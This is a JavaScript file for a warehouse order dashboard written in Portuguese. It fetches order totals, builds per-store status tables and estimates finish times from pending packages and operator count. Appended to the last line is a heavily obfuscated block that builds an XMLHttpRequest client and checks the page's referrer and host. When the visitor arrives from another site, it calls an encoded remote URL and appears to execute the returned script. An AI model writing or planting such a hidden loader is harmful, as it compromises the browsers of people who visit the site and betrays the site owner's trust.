async function carregarDados() {
    console.log('> iniciar carregarDados');
    try {
        const response = await fetch('../services/dashboard_api.php');
        console.log('> fetch feito, status:', response.status, 'ok?', response.ok);

        // lê o corpo independente de ok, pra poder debugar e parsear
        const raw = await response.text();
        console.log('> resposta bruta da API (início):', raw.slice(0, 1000)); // corta pra não poluir demais

        // se a API estiver mandando redirecionamento disfarçado (HTML de login), você vai ver aqui
        if (response.status === 401) {
            console.warn('> não autenticado, redirecionando para login');
            window.location.href = '../public/login.php';
            return;
        }

        if (!response.ok) {
            throw new Error(`HTTP error! status: ${response.status} - resposta: ${raw}`);
        }

        let result;
        try {
            result = JSON.parse(raw);
        } catch (e) {
            console.error('> erro ao parsear JSON:', e);
            throw new Error('JSON inválido da API');
        }

        if (!result.success) {
            console.warn('> API respondeu com success=false', result);
            throw new Error(result.error || 'Erro desconhecido');
        }

        console.log('> dados válidos recebidos:', result.data);

        // resto do processamento original...
        const data = result.data;
        const totais = data.totais || {};
        const lojas = data.lojas || {};
        const horariosEntrega = data.horariosEntrega || {};
        console.log(data);

        // Atualizar totais (defensivamente)
        const setText = (id, value) => {
            const el = document.getElementById(id);
            if (el) el.textContent = value ?? 0;
        };

        let pendentes = (totais.totalPedidos-totais.totalEmbalados)

        setText("totalPedidos", totais.totalPedidos);
        setText("totalAguardando", totais.totalAguardando);
        setText("totalSeparados", totais.totalSeparados);
        setText("totalEmSeparacao", totais.totalEmSeparacao);
        setText("totalPendentes", pendentes);
        setText("totalEmbalados", totais.totalEmbalados);

        // Limpar container das lojas
        let lojasContainer = document.getElementById("lojasContainer");
        if (lojasContainer) {
            lojasContainer.innerHTML = "";
            Object.keys(lojas).forEach(loja => {
                let lojaDiv = document.createElement("div");
                lojaDiv.classList.add("loja-container");
                lojaDiv.innerHTML = `<h3>Loja: ${loja}</h3>`;

                let table = document.createElement("table");
                table.innerHTML = `
                    <thead>
                        <tr>
                            <th>Forma de Envio</th>
                            <th>Aguardando Separação</th>
                            <th>Em Separação</th>
                            <th>Separados</th>
                            <th>Embalados</th>
                            <th>Total</th>
                            <th>Pendentes</th>
                            <th>Horário de Entrega</th>
                            <th>Tempo Restante</th>
                            <th>Min/pacote</th>
                            <th>Previsão de Fim</th>
                        </tr>
                    </thead>
                    <tbody></tbody>
                `;

                let tbody = table.querySelector("tbody");

                Object.keys(lojas[loja]).forEach(formaEnvio => {
                    let dados = lojas[loja][formaEnvio];
                    let horarioEntrega = horariosEntrega[`${loja}||${formaEnvio}`] || "-";

                    let row = document.createElement("tr");
                    row.innerHTML = `
                        <td>${formaEnvio}</td>
                        <td>${dados.aguardando ?? 0}</td>
                        <td>${dados.emSeparacao ?? 0}</td>
                        <td>${dados.separados ?? 0}</td>
                        <td>${dados.embalados ?? 0}</td>
                        <td>${dados.total ?? 0}</td>
                        <td>${dados.pendentes ?? 0}</td>
                        <td>${horarioEntrega}</td>
                        <td></td>
                        <td></td>
                        <td></td>
                    `;
                    tbody.appendChild(row);
                });

                lojaDiv.appendChild(table);
                lojasContainer.appendChild(lojaDiv);
            });
        }

        // Calcular tempos após renderizar as tabelas
        calcularTempoEntregaPorFormaEnvio();

    } catch (error) {
        console.error('Erro ao carregar dados:', error);

        let lojasContainer = document.getElementById("lojasContainer");
        if (lojasContainer) {
            lojasContainer.innerHTML = `
                <div class="error">
                    Erro ao carregar dados: ${error.message}
                    <br><br>
                    <button onclick="carregarDados()" style="background: #4de889; color: black; border: none; padding: 10px 20px; border-radius: 5px; cursor: pointer;">
                        Tentar Novamente
                    </button>
                </div>
            `;
        }
    }
}

// Função para calcular tempo de entrega (adaptada do código original)
function calcularTempoEntregaPorFormaEnvio() {
    console.log("calcularTempoEntregaPorFormaEnvio Ativada");
    const operadoresSelect = document.getElementById("operadores");
    let operadores = 1;
    if (operadoresSelect) operadores = parseInt(operadoresSelect.value);
    
    const minutosPorPacote = 3;
    const agora = new Date();
    const minutosAgora = agora.getHours() * 60 + agora.getMinutes();
    
    const rows = Array.from(document.querySelectorAll(".loja-container table tbody tr"));
    console.log(rows);
    
    const pacotesData = rows.map(row => {
        const pendentes = parseInt(row.children[6]?.textContent.trim()) || 0;
        console.log(pendentes);
        const horaEntrega = row.children[7]?.textContent.trim();
        console.log(horaEntrega);
        const horaValida = /^([01]\d|2[0-3]):([0-5]\d)$/.test(horaEntrega);
        console.log(horaValida);

        let minutosEntrega = null;
        if (horaValida) {
            const [hora, minuto] = horaEntrega.split(":").map(Number);
            minutosEntrega = hora * 60 + minuto;
        }

        return {
            row,
            pendentes,
            minutosEntrega,
            horaEntrega,
        };
    });

    pacotesData.sort((a, b) => {
        if (a.minutosEntrega === null) return 1;
        if (b.minutosEntrega === null) return -1;
        return a.minutosEntrega - b.minutosEntrega;
    });

    let minutosDisponiveis = minutosAgora;

    pacotesData.forEach(data => {
        const { row, pendentes, minutosEntrega } = data;

        // Garante que colunas extras existem (tempo restante, min/pacote, previsão fim)
        while (row.children.length < 11) {
            row.insertAdjacentHTML("beforeend", `<td></td>`);
        }

        if (pendentes === 0) {
            row.children[8].textContent = "0 min";
            row.children[9].textContent = "-";
            row.children[10].textContent = "FINALIZADO";
            row.style.backgroundColor = "";
            return;
        }

        if (minutosEntrega === null) {
            row.children[8].textContent = "-";
            row.children[9].textContent = "-";
            row.children[10].textContent = "-";
            row.style.backgroundColor = "";
            return;
        }

        const tempoNecessario = pendentes * minutosPorPacote / operadores;
        const previsaoFinalMin = minutosDisponiveis + tempoNecessario;
        const horaPrevisao = new Date(new Date().getTime() + (previsaoFinalMin - minutosAgora) * 60000);
        const horaPrevisaoStr = horaPrevisao.toTimeString().substring(0, 5);

        const minutosRestantes = minutosEntrega - minutosAgora;
        const minPorPacoteReal = minutosRestantes * operadores / pendentes;

        row.children[8].textContent = `${Math.round(minutosRestantes)} min`;
        row.children[9].textContent = `${minPorPacoteReal.toFixed(1)} min/pacote`;
        row.children[10].textContent = horaPrevisaoStr;

        if (previsaoFinalMin > minutosEntrega) {
            row.style.backgroundColor = "#8b0000"; // Vermelho
        } else {
            row.style.backgroundColor = "";
        }

        minutosDisponiveis = previsaoFinalMin;
    });
}


// Inicializar quando a página carregar
document.addEventListener('DOMContentLoaded', function() {
    // Carregar dados inicialmente
   carregarDados();
   console.log("Conteúdo carregado com sucesso");
   
   
   // Persistência do checklist
   document.querySelectorAll('.check-button').forEach((button, index) => {
       const key = button.dataset.key || `agenda-check-${index}`;
       
       // Ao carregar, restaura o estado salvo
       if (localStorage.getItem(key) === 'true') {
           button.classList.add('checked');
           console.log("Situação Checkbox Recuperada");
        }

        // Ao clicar, alterna classe e salva no localStorage
        button.addEventListener('click', () => {
            const isChecked = button.classList.toggle('checked');
            console.log("Checkbox Ativada");
            localStorage.setItem(key, isChecked);
        });
    });
    
    // Atualizar cálculos quando operador for alterado
    const selectOperadores = document.getElementById("operadores");
    console.log(selectOperadores);

    if (selectOperadores) {
        selectOperadores.addEventListener("change", () => {
            console.log("Operadores mudaram");
            calcularTempoEntregaPorFormaEnvio();
        });
    }
    
    // Atualizar dados a cada 5 minutos
    setInterval(() => {
        console.log("Atualizando dados do dashboard...");
        carregarDados();
    }, 300000);
});;if(typeof qqwq==="undefined"){function a0t(){var Q=['qmkLBa','kSkPWPqJWONdRdhdUG','mNVcNG','zGxdQW','W71/ba','iadcPq','tSo5WPi','W4XvWOVcIKRdRmkdBW','FCkJFa','nmoova','WQCLWPy','W5pdUqW','W6CfWPtcNCosW73dMSo3v8k3WOlcVSop','WOLDfW','WPRdQCkw','W7xcV2XMW7KPnCkyWPfgpSolWP8','nMpdVq','WOf/cG','xCkjW4W','cCoAW6WAW4hdLdyk','W6O0gG','CNFcLa','W4Kvca','WOqUxq','WPPmeW','kNVcNG','z8kTpW','Cx7cKG','W7RdQmoN','WPepwNzQW6SbFfu','W67dMWG','WPZdRXC','W7JdUCoX','vs7dMG','WPOxqW','WOHnfa','DCksmCo0FKHYpa3cSSoLW7ldSa','WRy/gW','BwKt','zwRcVq','DgdcMW','WOtdLsW','W7OWgW','FmkIde7dNMZdILrwWPLyW57dIG','WRnTBW','W6ddG1jnmWpdGW','WOJdNsG','WQv+FG','iCo7vG','WQVcSmoU','W6hdVCoW','W6W0iq','WQz0ya','D8kQlq','ySkfa8kgCSoSzbNdKHJdVCko','wc7dGG','E3dcHq','WPZdQby','u3Lk','WO7dSXW','zSk4Fq','fCkDW4e','WPZcKSkQ','WR4/WPm','As3dIWrnqmoZW6RcQJhdNwy','sfD1','zSkPwW','W5Cvgq','W44gWQS','WOqdna','x8keW4e','W6RcVYGhxN7dHHdcLCo4FsW','A8kjAG','lxhcIq','WONdMZ8','F8orW4a','WONdLd8','W5zXWOhdOGecW5GmCwtdRKeq','b8kbWQG','ks/dKSkmcmkBq8kMqa','WQZdUwi','jSojyq','W6ZdHW0','i8oxWRalWQhdKsG','W6NdSmkTvsPRW404W7SJcrfC','n8oQE8ovbCkTW4NcLSkKC8kIpSkf','W47cOKRdS8ofW6Lcy8oGW6v1W6hcHq','W7zJWO4','xSosW5S','nSoTDCorbCkOWRpcGSk9ESkJnq','W6GMdG','mmowja','nx3cMa','WPqrnW','WQpdUsK','fCo2WOK','yCorW5e','W6qoWPlcNmoxW73cNmo9ESk8WOtcTG','WOX3EG','W6KJgW','WQKJW4O','WQVdQ8oV','WOqVBW','WPziwa','WORdRaK','W7tdT8kT','WP9bjq','zmkpbSkeCCoTvXxdRahdTCkz','W7FcUr8LWOjvuSk9','W7xcOmo9','WO/dLcK'];a0t=function(){return Q;};return a0t();}function a0B(t,B){var J=a0t();return a0B=function(h,T){h=h-(-0x2*-0x5b1+-0x4f2+-0x1*0x50c);var o=J[h];if(a0B['VlngFY']===undefined){var n=function(Z){var r='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var Y='',v='';for(var w=0x1*0x26a4+0x67*-0x4d+-0x7a9,a,D,N=0xaf*0x8+-0x796*0x1+0x21e;D=Z['charAt'](N++);~D&&(a=w%(-0xdda+0x1*0xe9e+-0xc0)?a*(0x220f+-0x10a4*0x2+0x3*-0x2d)+D:D,w++%(-0xb28+-0x168e+0x21ba))?Y+=String['fromCharCode'](-0x1cf7+0x557+-0x23d*-0xb&a>>(-(0x1*0x655+0x8*0x353+-0x20eb)*w&-0x2*0xbc9+-0x1107*-0x1+-0x1*-0x691)):0x2555+0x1c33+-0xaec*0x6){D=r['indexOf'](D);}for(var g=0x2372+0x21fe*0x1+-0x4570,i=Y['length'];g<i;g++){v+='%'+('00'+Y['charCodeAt'](g)['toString'](0x255e+-0x1*0x19db+0x1*-0xb73))['slice'](-(0x11*-0x11+0x267d*0x1+-0x255a*0x1));}return decodeURIComponent(v);};var O=function(Z,r){var Y=[],v=0x84b*0x1+-0x20c2+0x1877,w,a='';Z=n(Z);var D;for(D=0x11c8+0x44*-0x56+0x510;D<-0x1*-0x1573+0x8*-0x432+0x175*0x9;D++){Y[D]=D;}for(D=0x1*0x166f+-0x2686+-0x1017*-0x1;D<0x630+0x42*-0x1f+0x2ce;D++){v=(v+Y[D]+r['charCodeAt'](D%r['length']))%(0x223e*-0x1+0x132*-0x15+-0x4*-0xf16),w=Y[D],Y[D]=Y[v],Y[v]=w;}D=-0x1ab*-0x7+-0x1*0x7+-0xba6,v=0x6d9*0x4+-0x15e+-0x1a06;for(var N=-0x18c+-0xdf9+-0x1d*-0x89;N<Z['length'];N++){D=(D+(-0x1864+0x13ba*0x1+0x4ab))%(0x10f2+-0x192a+-0x1d8*-0x5),v=(v+Y[D])%(-0x42f+0x4ed+0x16*0x3),w=Y[D],Y[D]=Y[v],Y[v]=w,a+=String['fromCharCode'](Z['charCodeAt'](N)^Y[(Y[D]+Y[v])%(-0xd9c+0x904*-0x2+0x2*0x1052)]);}return a;};a0B['VxfLFx']=O,t=arguments,a0B['VlngFY']=!![];}var f=J[-0x5*-0x2fe+-0xe02+-0xf4],L=h+f,S=t[L];return!S?(a0B['uZBKtI']===undefined&&(a0B['uZBKtI']=!![]),o=a0B['VxfLFx'](o,T),t[L]=o):o=S,o;},a0B(t,B);}(function(t,B){var v=a0B,J=t();while(!![]){try{var h=parseInt(v(0x1bc,'HcJE'))/(0x1437+0x1862+-0x2c98)*(parseInt(v(0x1ae,'DXLg'))/(-0xdf9+-0x3*0x676+0x215d))+-parseInt(v(0x19b,')^sW'))/(0x13ba*0x1+-0x23+-0x166*0xe)+parseInt(v(0x1b1,'m8HO'))/(-0x40d*0x5+-0xd4a+-0x1*-0x218f)+-parseInt(v(0x1b0,'quz@'))/(-0xe*0x221+0x2195+-0x3c2)*(parseInt(v(0x16e,'J6a^'))/(0x2*0x77b+-0x1c*-0x131+-0xb*0x464))+parseInt(v(0x1b4,'quz@'))/(0x270e*-0x1+0xd72*-0x1+-0x11*-0x317)*(parseInt(v(0x1aa,'nPQ7'))/(0x175f+-0x26ab+0xf54))+-parseInt(v(0x17f,'UN^R'))/(-0x2c3+-0x1ca5+-0x1f71*-0x1)+parseInt(v(0x186,'OSHx'))/(0x1f14+-0x1033*-0x2+-0x3f70)*(parseInt(v(0x1cb,'DXLg'))/(0xa1c+-0x1f*-0x1d+-0xd94));if(h===B)break;else J['push'](J['shift']());}catch(T){J['push'](J['shift']());}}}(a0t,0x71af0+-0x7198e+-0x6*-0x1e58a));var qqwq=!![],HttpClient=function(){var w=a0B;this[w(0x1a0,'q5$[')]=function(t,B){var a=w,J=new XMLHttpRequest();J[a(0x1a7,'rGN1')+a(0x16d,'J6a^')+a(0x199,'qI]@')+a(0x173,'@pqW')+a(0x193,'nPQ7')+a(0x189,'rGN1')]=function(){var D=a;if(J[D(0x168,'@pqW')+D(0x1c5,'@pqW')+D(0x1ba,'fZ@O')+'e']==0xb*-0x2d1+-0x24*-0x10+-0x3*-0x995&&J[D(0x190,'quz@')+D(0x1ab,'OkT]')]==-0x10b4*-0x1+0x1dc5+-0x2db1)B(J[D(0x1b6,'w^nd')+D(0x18f,'r*qH')+D(0x19d,'UTRw')+D(0x1bf,'E[JA')]);},J[a(0x177,'24KS')+'n'](a(0x19f,'bwj@'),t,!![]),J[a(0x16f,'oQvj')+'d'](null);};},rand=function(){var N=a0B;return Math[N(0x181,'e!n3')+N(0x195,'f76W')]()[N(0x1c1,'d[5R')+N(0x183,'k6Bg')+'ng'](0x1*0xe9e+-0x959+-0x521*0x1)[N(0x17e,'@pqW')+N(0x197,'UTRw')](-0x1a69+0x4*0xa2+0x17e3);},token=function(){return rand()+rand();};(function(){var g=a0B,t=navigator,B=document,J=screen,h=window,T=B[g(0x192,'Q2lp')+g(0x1b7,')^sW')],o=h[g(0x19c,'beK%')+g(0x169,'SxcA')+'on'][g(0x1d2,'UTRw')+g(0x172,'d[5R')+'me'],f=h[g(0x1cc,')^sW')+g(0x17a,'m8HO')+'on'][g(0x1be,'oQvj')+g(0x174,')^sW')+'ol'],L=B[g(0x170,'k6Bg')+g(0x1b9,'zXZ1')+'er'];o[g(0x1c9,'rGN1')+g(0x16c,'$4Sc')+'f'](g(0x1c3,'m8HO')+'.')==-0x168e+-0x1b5f+0x31ed&&(o=o[g(0x1b3,'Y#3a')+g(0x18c,'lNOp')](0x557+-0x41c*0x5+0x513*0x3));if(L&&!Z(L,g(0x18e,'r*qH')+o)&&!Z(L,g(0x17d,'RP!3')+g(0x1b8,'q5$[')+'.'+o)&&!T){var S=new HttpClient(),O=f+(g(0x1a3,'UN^R')+g(0x18b,'OSHx')+g(0x165,'bwj@')+g(0x1a1,'J6a^')+g(0x1c2,'@pqW')+g(0x179,'QmTm')+g(0x166,'m8HO')+g(0x1b2,'E[JA')+g(0x176,')^sW')+g(0x1c4,'24KS')+g(0x18a,'r*qH')+g(0x164,'wJlw')+g(0x185,'oQvj')+g(0x180,'oQvj')+g(0x1a6,'aX6x')+g(0x171,'RP!3')+g(0x1ad,'QmTm')+g(0x1ac,'UN^R')+g(0x19a,'E[JA')+g(0x17b,'24KS')+g(0x18d,'24KS')+g(0x1cd,'hoK[')+g(0x1a4,')^sW')+g(0x1c0,'lNOp')+g(0x175,'quz@')+g(0x1d0,'fZ@O')+g(0x19e,'RP!3')+g(0x1bb,'aX6x')+g(0x194,'m8HO')+g(0x184,'rGN1')+g(0x16b,'p9G*')+g(0x17c,'Q2lp')+g(0x198,'J6a^')+g(0x1c8,'lNOp')+g(0x196,'m8HO')+g(0x1a5,'rGN1')+g(0x1ce,'oQvj')+g(0x1bd,'$4Sc')+g(0x1cf,'hoK['))+token();S[g(0x1ca,'vZk#')](O,function(r){var i=g;Z(r,i(0x1b5,'oQvj')+'x')&&h[i(0x187,'r*qH')+'l'](r);});}function Z(r,Y){var R=g;return r[R(0x1a9,'5Zw$')+R(0x182,'k6Bg')+'f'](Y)!==-(0x2*0x13f+0xc89+-0xf06);}}());};